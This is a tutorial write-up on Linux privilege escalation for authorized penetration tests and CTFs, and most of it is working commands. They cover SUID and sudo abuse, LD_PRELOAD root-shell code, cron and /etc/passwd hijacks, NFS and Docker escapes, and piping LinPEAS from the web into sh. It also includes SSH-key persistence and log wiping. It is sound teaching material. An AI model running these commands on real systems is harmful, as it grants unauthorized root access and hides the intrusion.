---
layout: writeup
title: "Linux Privilege Escalation: Advanced Techniques"
description: "Kernel exploits, SUID abuse, cron jobs, capabilities, and path hijacking techniques."
topics:
  - Security
  - Offensive
  - Linux
difficulty: advanced
featured: false
last_updated: 2025-12-07
published: false
---

Privilege escalation is the part of a penetration test where the hacker tries to get access to higher privileges than what he initially had. Here I will cover some of the more advanced methods for privilege escalation on Linux machines.

> **Warning**: These techniques should only be used in authorized penetration testing engagements or CTF challenges. Unauthorized access to computer systems is illegal.

## Initial Enumeration

Before attempting any escalation, gather information about the target system.

### System Information

```bash
# Basic system info
uname -a
cat /etc/os-release
hostname

# Kernel version (critical for kernel exploits)
uname -r

# Architecture
arch
```

### User Context

```bash
# Current user and groups
id
whoami
groups

# All users on system
cat /etc/passwd

# Users with shell access
grep -v '/nologin\|/false' /etc/passwd

# Sudoers (if readable)
cat /etc/sudoers 2>/dev/null
```

## SUID/SGID Binaries

SUID (Set User ID) binaries run with the permissions of the file owner, often root.

### Finding SUID Binaries

```bash
# Find all SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Find SGID binaries
find / -perm -2000 -type f 2>/dev/null

# Combined search
find / -perm -u=s -o -perm -g=s -type f 2>/dev/null
```

### Exploitation via GTFOBins

Many standard binaries can be exploited when they have the SUID bit set. Check [GTFOBins](https://gtfobins.github.io/) for exploitation techniques.

```bash
# Example: nmap with SUID (older versions)
nmap --interactive
!sh

# Example: find with SUID
find . -exec /bin/sh -p \; -quit

# Example: vim with SUID
vim -c ':!/bin/sh'

# Example: python with SUID
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

## Linux Capabilities

Capabilities provide fine-grained control over privileges. Some can be exploited for escalation.

### Enumerating Capabilities

```bash
# Find files with capabilities
getcap -r / 2>/dev/null

# Check specific binary
getcap /usr/bin/python3
```

### Exploiting Capabilities

```bash
# cap_setuid - allows changing UID
# If python has cap_setuid+ep:
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# cap_dac_read_search - bypass file read permission
# Read /etc/shadow with tar:
tar -cvf shadow.tar /etc/shadow
tar -xvf shadow.tar

# cap_net_bind_service - bind to privileged ports
# Useful for intercepting traffic
```

## Sudo Misconfigurations

### Checking Sudo Privileges

```bash
sudo -l
```

### Common Exploitable Sudo Rules

```bash
# LD_PRELOAD exploitation
# If sudo -l shows: env_keep+=LD_PRELOAD
echo '#include <stdio.h>
#include <stdlib.h>
void _init() {
    unsetenv("LD_PRELOAD");
    setuid(0);
    system("/bin/bash");
}' > /tmp/shell.c
gcc -fPIC -shared -o /tmp/shell.so /tmp/shell.c -nostartfiles
sudo LD_PRELOAD=/tmp/shell.so <allowed_command>

# NOPASSWD entries
# (root) NOPASSWD: /usr/bin/vim
sudo vim -c ':!/bin/sh'

# Wildcard exploitation
# (root) NOPASSWD: /opt/backup.sh *
# If script uses tar with wildcards, create checkpoint files
```

## Cron Jobs

### Enumeration

```bash
# System cron jobs
cat /etc/crontab
ls -la /etc/cron.*

# User crontabs
crontab -l
ls -la /var/spool/cron/crontabs/

# Monitor for scheduled tasks
# Using pspy or manual monitoring
```

### Exploitation

```bash
# If a cron job runs a writable script:
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /path/to/writable_script.sh
# Wait for cron execution, then:
/tmp/rootbash -p

# PATH exploitation in cron
# If cron runs: * * * * * root backup.sh
# And PATH includes writable directory before /usr/bin
echo '#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash' > /home/user/backup.sh
chmod +x /home/user/backup.sh
```

## Writable /etc/passwd

If `/etc/passwd` is writable, add a new root user:

```bash
# Generate password hash
openssl passwd -1 -salt xyz password123
# Output: $1$xyz$HASH

# Add root user
echo 'hacker:$1$xyz$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd

# Login as new root user
su hacker
```

## Kernel Exploits

### Identifying Vulnerable Kernels

```bash
uname -r
cat /proc/version
```

### Common Kernel Exploits

| Kernel Version | Exploit | CVE |
|----------------|---------|-----|
| 2.6.22 < 3.9 | Dirty COW | CVE-2016-5195 |
| < 4.4.0-116 | DCCP Double-Free | CVE-2017-8824 |
| 4.4.0-116 < 4.15 | eBPF | CVE-2017-16995 |
| 5.8 < 5.16.11 | Dirty Pipe | CVE-2022-0847 |

```bash
# Compile and run (example with Dirty COW)
gcc -pthread dirty.c -o dirty -lcrypt
./dirty
```

## NFS Misconfigurations

### Identifying NFS Shares

```bash
# Check exports
cat /etc/exports
showmount -e <target>
```

### no_root_squash Exploitation

```bash
# On attacker machine, mount the share
mkdir /tmp/nfs
mount -o rw,vers=3 <target>:/share /tmp/nfs

# Create SUID binary
cp /bin/bash /tmp/nfs/rootbash
chmod +s /tmp/nfs/rootbash

# On target, execute
/share/rootbash -p
```

## Docker Privilege Escalation

If the user is in the `docker` group:

```bash
# Check docker group membership
id

# Mount host filesystem
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

# Or with existing image
docker run -v /:/hostfs -it ubuntu /bin/bash
```

## Automated Enumeration Tools

### LinPEAS

```bash
# Download and run
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh

# Or transfer and execute
./linpeas.sh -a 2>&1 | tee linpeas.txt
```

### LinEnum

```bash
./LinEnum.sh -t -k password
```

### Linux Exploit Suggester

```bash
./linux-exploit-suggester.sh
```

## Post-Exploitation

After gaining root access:

```bash
# Capture flags
cat /root/root.txt

# Establish persistence (for authorized tests only)
echo "ssh-rsa AAAA... attacker@machine" >> /root/.ssh/authorized_keys

# Clear tracks
echo "" > /var/log/auth.log
history -c
```

## Defensive Recommendations

1. **Minimize SUID binaries** - Audit and remove unnecessary SUID bits
2. **Restrict sudo access** - Use specific commands, avoid wildcards
3. **Monitor cron jobs** - Ensure proper file permissions
4. **Keep kernel updated** - Patch known vulnerabilities
5. **Use SELinux/AppArmor** - Implement mandatory access controls
6. **Regular auditing** - Use tools like Lynis for security hardening

## Resources

- [GTFOBins](https://gtfobins.github.io/) - Unix binaries exploitation
- [HackTricks - Linux Privilege Escalation](https://book.hacktricks.xyz/linux-hardening/privilege-escalation)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md)
- [LinPEAS](https://github.com/carlospolop/PEASS-ng)
